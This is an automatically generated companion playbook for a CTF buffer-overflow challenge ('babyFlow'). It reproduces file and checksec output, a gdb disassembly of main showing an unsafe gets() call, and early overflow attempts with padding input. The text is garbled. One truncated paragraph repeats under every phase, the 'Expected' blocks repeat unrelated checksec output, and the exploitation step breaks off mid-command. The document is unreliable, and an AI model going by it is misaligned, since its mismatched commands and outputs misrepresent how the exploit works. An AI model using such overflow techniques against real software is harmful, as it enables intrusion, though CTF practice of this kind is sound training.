# Imported HTML

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-12B0E5BEB5245E1F`
> Repository: siunam321/CTF-Writeups
> Original path: Incognito-4.0/pwn/babyFlow/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Incognito-4.0/pwn/babyFlow/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Imported HTML and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

netcat, python, gdb, checksec, file, wireshark

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: It's an ELF 32-bit executable! checksec: As you can see, it has no memory protection at all. Let's try to run it: In here, the executable will ask us for input. Then, we can use gdb to disassemble the binary: (I'm using gef plugin) First, we want to know what the main() function is doing: In 0x0804927d , it calls a function called puts(), which should prints out "can you pass me?". Then, in 0x0804928c , it calls a function called gets(), which is gettin

```bash
┌[siunam♥earth]-(~/ctf/Incognito-4.0/pwn/babyFlow)-[2023.02.18|14:37:24(HKT)]
└> file babyFlow
babyFlow: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=e5fdcc6030ccf9d36747c71494f2c13507cf5a5a, for GNU/Linux 4.4.0, not stripped
┌[siunam♥earth]-(~/ctf/Incognito-4.0/pwn/babyFlow)-[2023.02.18|14:38:15(HKT)]
└> chmod +x babyFlow
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Incognito-4.0/pwn/babyFlow)-[2023.02.18|14:38:42(HKT)]
└> checksec babyFlow
[!] Could not populate PLT: invalid syntax (unicorn.py, line 110)
[*] '/home/siunam/ctf/Incognito-4.0/pwn/babyFlow/babyFlow'
 Arch: i386-32-little
 RELRO: Partial RELRO
 Stack: No canary found
 NX: NX disabled
 PIE: No PIE (0x8048000)
 RWX: Has RWX segments
...
┌[siunam♥earth]-(~/ctf/Incognito-4.0/pwn/babyFlow)-[2023.02.18|14:38:44(HKT)]
└> gdb babyFlow
[...]
gef➤

### enumeration: Enumeration (command 2)

In this challenge, we can download a file: It's an ELF 32-bit executable! checksec: As you can see, it has no memory protection at all. Let's try to run it: In here, the executable will ask us for input. Then, we can use gdb to disassemble the binary: (I'm using gef plugin) First, we want to know what the main() function is doing: In 0x0804927d , it calls a function called puts(), which should prints out "can you pass me?". Then, in 0x0804928c , it calls a function called gets(), which is gettin

```bash
┌[siunam♥earth]-(~/ctf/Incognito-4.0/pwn/babyFlow)-[2023.02.18|14:42:40(HKT)]
└> ./babyFlow
can you pass me?
hello
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Incognito-4.0/pwn/babyFlow)-[2023.02.18|14:38:42(HKT)]
└> checksec babyFlow
[!] Could not populate PLT: invalid syntax (unicorn.py, line 110)
[*] '/home/siunam/ctf/Incognito-4.0/pwn/babyFlow/babyFlow'
 Arch: i386-32-little
 RELRO: Partial RELRO
 Stack: No canary found
 NX: NX disabled
 PIE: No PIE (0x8048000)
 RWX: Has RWX segments
...
┌[siunam♥earth]-(~/ctf/Incognito-4.0/pwn/babyFlow)-[2023.02.18|14:38:44(HKT)]
└> gdb babyFlow
[...]
gef➤

### enumeration: Enumeration (command 3)

In this challenge, we can download a file: It's an ELF 32-bit executable! checksec: As you can see, it has no memory protection at all. Let's try to run it: In here, the executable will ask us for input. Then, we can use gdb to disassemble the binary: (I'm using gef plugin) First, we want to know what the main() function is doing: In 0x0804927d , it calls a function called puts(), which should prints out "can you pass me?". Then, in 0x0804928c , it calls a function called gets(), which is gettin

```bash
gef➤ disassemble main
Dump of assembler code for function main:
 0x08049256 : lea ecx,[esp+0x4]
 0x0804925a : and esp,0xfffffff0
 0x0804925d : push DWORD PTR [ecx-0x4]
 0x08049260 : push ebp
 0x08049261 : mov ebp,esp
 0x08049263 : push ebx
 0x08049264 : push ecx
 0x08049265 : sub esp,0x50
 0x08049268 : call 0x80490f0 
 0x0804926d : add ebx,0x2d87
 0x08049273 : sub esp,0xc
 0x08049276 : lea eax,[ebx-0x1fe4]
 0x0804927c : push eax
 0x0804927d : call 0x8049070

0x08049282 : add esp,0x10
 0x08049285 : sub esp,0xc
 0x08049288 : lea eax,[ebp-0x58]
 0x0804928b : push eax
 0x0804928c : call 0x8049050

0x08049291 : add esp,0x10
 0x08049294 : sub esp,0xc
 0x08049297 : lea eax,[ebp-0x58]
 0x0804929a : push eax
 0x0804929b : call 0x804922b

0x080492a0 : add esp,0x10
 0x080492a3 : mov eax,0x0
 0x080492a8 : lea esp,[ebp-0x8]
 0x080492ab : pop ecx
 0x080492ac : pop ebx
 0x080492ad : pop ebp
 0x080492ae : lea esp,[ecx-0x4]
 0x080492b1 : ret
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Incognito-4.0/pwn/babyFlow)-[2023.02.18|14:38:42(HKT)]
└> checksec babyFlow
[!] Could not populate PLT: invalid syntax (unicorn.py, line 110)
[*] '/home/siunam/ctf/Incognito-4.0/pwn/babyFlow/babyFlow'
 Arch: i386-32-little
 RELRO: Partial RELRO
 Stack: No canary found
 NX: NX disabled
 PIE: No PIE (0x8048000)
 RWX: Has RWX segments
...
┌[siunam♥earth]-(~/ctf/Incognito-4.0/pwn/babyFlow)-[2023.02.18|14:38:44(HKT)]
└> gdb babyFlow
[...]
gef➤

### exploitation: Exploitation

Armed with above information, we can try to overflow the EIP register, so that we can execute /bin/sh! In gdb, we can set a breakpoint. Let's set it in *main+54, which is the gets() function is being called: Then, we can run the executable:

```bash
gef➤ break *main+54
Breakpoint 1 at 0x804928c
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Incognito-4.0/pwn/babyFlow)-[2023.02.18|15:09:26(HKT)]
└> python3 -c "print('A'*20)"
AAAAAAAAAAAAAAAAAAAA
...
gef➤ r
[...]
can you pass me?
[...]
gef➤ n
Single stepping until exit from function main,
which has no line number information.
AAAAAAAAAAAAAAAAAAAA

Program received signal SIGILL, Illegal instruction.
0xffffcf3e in ?? ()
[...]
──────────────────────────────────────────────────────────────────────────────────────────── registers ────
$eax : 0x0 
$ebx : 0x804926d →

add ebx, 0x2d87 $ecx : 0xf7ffda40 → 0x00000000 $edx : 0xffffcdf4 → "AAAA" $esp : 0xf7ffda40 → 0x00000000 $ebp : 0x41414141 ("AAAA"?) $esi : 0x804bef4 → 0x8049180 → endbr32 $edi : 0xf7ffcb80 → 0x00000000 $eip : 0xffffcf3e → 0xd186ffff $eflags: [zero carry PARITY adjust SIGN trap INTERRUPT direction overflow RESUME virtualx86 identification] $cs: 0x23 $ss: 0x2b $ds: 0x2b $es: 0x2b $fs: 0x00 $gs: 0x63 [...] ``` As you can see, the EIP register is not overflowed with `41`'s (A). **Let's try to add more 4 bytes:** ```shell ┌[siunam♥earth]-(~/ctf/Incognito-4.0/pwn/babyFlow)-[2023.02.18|15:09:29(HKT)] └> python3 -c "print('A'*20 +

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Incognito-4.0/pwn/babyFlow/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Incognito-4.0/pwn/babyFlow/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
